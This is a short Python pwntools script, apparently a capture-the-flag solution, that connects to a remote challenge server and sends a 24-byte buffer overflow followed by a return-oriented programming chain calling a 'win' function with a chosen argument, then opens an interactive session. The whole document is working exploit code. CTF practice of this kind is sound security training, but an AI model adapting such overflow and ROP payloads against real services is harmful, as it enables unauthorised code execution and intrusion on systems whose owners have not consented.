from pwn import *

HOST, PORT = '0.0.0.0', 31337
HOST, PORT = 'chal.sieberr.live', 21001
r = remote(HOST, PORT)

pop_rdi = 0x40119e
win = 0x4011a3
ret = 0x40101a
r.sendline(b"A" * 24 + p64(ret) + p64(pop_rdi) + p64(67416741) + p64(win))

r.interactive()